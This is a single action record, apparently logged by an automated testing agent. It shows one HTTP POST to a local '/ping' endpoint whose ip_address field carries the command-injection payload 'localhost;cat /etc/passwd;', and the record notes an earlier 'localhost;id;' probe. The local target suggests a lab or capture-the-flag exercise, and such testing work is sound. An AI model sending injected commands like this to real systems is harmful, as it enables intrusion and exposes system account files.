# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if response differs from localhost;id; baseline to confirm command execution context","directly_call_identifier":"ping_cmdi_cat_etc_passwd","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"ip_address=localhost;cat /etc/passwd;","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32808/ping"}}
```

